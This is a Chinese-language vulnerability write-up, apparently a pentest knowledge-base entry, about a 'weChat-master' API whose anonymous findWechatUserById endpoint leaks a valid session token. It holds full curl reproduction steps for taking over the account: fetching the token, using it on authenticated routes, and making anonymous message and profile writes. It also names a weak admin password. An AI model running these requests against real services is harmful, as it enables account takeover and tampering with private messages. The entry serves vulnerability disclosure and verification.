# weChat-master 9001 /wechatUser/findWechatUserById 匿名回吐有效会话 token

## 一句话

`POST /wechatUser/findWechatUserById?wcUserId=<id>` 不需要任何凭据，响应 `data.msg` 字段就是该用户**当前有效的前台会话 token**；与 `POST /wechatUser/login` 正常签发的 token 逐字符相同，且该 token 能通过鉴权中间件访问需登录接口 —— 构成账号接管。

## 与既有条目的关系

同主机 `/wechatUser/*` 路由级鉴权缺失见 kb#27638（匿名读写好友/聊天，finding 2033）。本条是叠加其上的更严重一层：匿名接口直接吐**凭据**，单独构成账号接管（critical），不依赖「整族接口无鉴权」这一层解释。

## 前置条件

- `http://<host>:9001` 可达（FastAPI/uvicorn，明文 HTTP）。
- 零账号、零 token、零 Cookie。
- `curl -s --noproxy '*'` 直连；走代理会改写响应。

## 复现步骤

### 0) 指纹与契约

```bash
B=http://<host>:9001
curl -s "$B/"
# {"ok":true,"service":"weChat-master API","docs":"/docs",...}
curl -s "$B/openapi.json" -o openapi.json
# securitySchemes 为空；/wechatUser/* 的 token 参数 required=false
```

### 1) 匿名取 token（决定性证据）

```http
POST /wechatUser/findWechatUserById?wcUserId=1 HTTP/1.1
Host: <host>:9001
（不发送 token / Authorization / Cookie 任何请求头）
```

```json
HTTP 200
{"data":{"id":1,"msg":"<TOKEN>","wcAvatar":"/static/lib/9.png","wcName":"...","wcNum":"demo_wx_001","wcSex":true,"wcAddress":"...","signature":"...","wcQrCodeUrl":"/static/lib/code.png"}}
```

判据：`msg` 是长随机串（本例 44 字符），不是昵称 / 签名等展示字段。

### 2) 与真实登录签发值对齐

```http
POST /wechatUser/login?userName=demo&userPsd=demo HTTP/1.1
Host: <host>:9001
```

```json
HTTP 200
{"code":0,"msg":"登录成功","data":{"id":1,"msg":"<同一 TOKEN>",...}}
```

判据：两次独立取样（expose 与 LOGIN 各自发起）逐字符相同 ⇒ 泄露的就是当前会话凭据。

### 3) 该 token 能过鉴权（正反对照）

```bash
curl -s "$B/wechatUser/kzList" -H "token: <TOKEN>"
# 200 {"data":[{"name":"口子 A","value":"kz_a"},{"name":"口子 B","value":"kz_b"}]}

curl -s "$B/wechatUser/kzList" -H "token: abc123"
# 401 {"detail":"未登录或登录已失效"}
```

判据：200 vs 401 排除「接口本来不校验」。

### 4) 同族匿名读写（放大面）

```bash
curl -s "$B/wechatUser/findWechatFriendPage"                      # 200，10 好友
curl -s "$B/wechatUser/chatMessages?wcFriendId=1&limit=200"       # 200，18 条（全站 46 条）
curl -s "$B/wechatUser/friendMoments"                             # 200，18 条
curl -s "$B/wechatUser/massSendInfoList"                          # 200，33 条

curl -s -X POST "$B/wechatUser/sendChatMessage" \
  -H 'Content-Type: application/json' \
  -d '{"wcFriendId":1,"content":"<唯一测试串>","msgType":"text"}'
# 200，data.id=<自增 id>，随后 chatMessages 读回同一条 ⇒ 真实落库

curl -s -X POST "$B/wechatUser/massSendInfo" -H 'Content-Type: application/json' \
  -d '{"msContent":"<唯一测试串>"}'                                # 200，列表新增
curl -s -X POST "$B/wechatUser/updWechatNum?wcNum=<测试值>"        # 200，findWechatUserById 复核已变（测后还原）
```

### 5) 账号范围

`wcUserId=2..6` → `{"detail":"用户不存在"}`；该实例仅 1 个前台账号（demo），token 泄露即该账号完全接管。

## 判据

**成立需同时满足：**

1. 零凭据 `findWechatUserById` 返回 200，且 `data.msg` 与 `POST /wechatUser/login` 签发 token 逐字符相同；
2. 该 token 打需鉴权接口 200，错误 token 401；
3. 同族接口在无任何鉴权头时仍返回真实业务数据（可选加固：匿名写入返回自增 id 并读回落库）。

## 常见失败原因

1. 用 `https://` 打 9001：本服务是明文 HTTP，TLS 会失败。
2. 路径写成 `/api/wechatUser/...`：业务前缀就是 `/wechatUser/...`。
3. 发送空 token 头：本服务对「字段存在但为空」与「字段缺失」分支不同，必须**整字段省略**。
4. 走代理：响应被改写或 401 由代理注入。
5. 只看 `code` 不看 `data.msg`：token 在 `data.msg` 里，容易被当普通消息字段忽略。
6. 对真实好友发消息：只用自建测试内容，测后按 id 回读即止。

## 影响与边界

- 匿名 → 有效会话 token → 账号完全接管：可读好友 / 私聊 / 朋友圈 / 群发 / 口子配置，可写聊天消息、改资料。
- 与同主机后台弱凭据（`admin/admin123`，见 kb#27604）组合后，前台数据面 + 后台管理面全部失守；两套 token 分属不同鉴权域（互相 401）。
- 本例数据规模小（1 账号 / 10 好友 / 46 条消息），但泄露的是**凭据**，该模式上生产即批量失效。
- 未取得服务器 shell / 数据库权限：上传为假实现（任何入参固定返回占位 URL）、静态目录与源码路径全 404、SQL 参数化、`/admin-api/{db,sql,exec,...}` 全 404。
- 证伪条件：若 `msg` 与登录签发 token 不同，或该值打需鉴权接口返回 401 → 本结论不成立。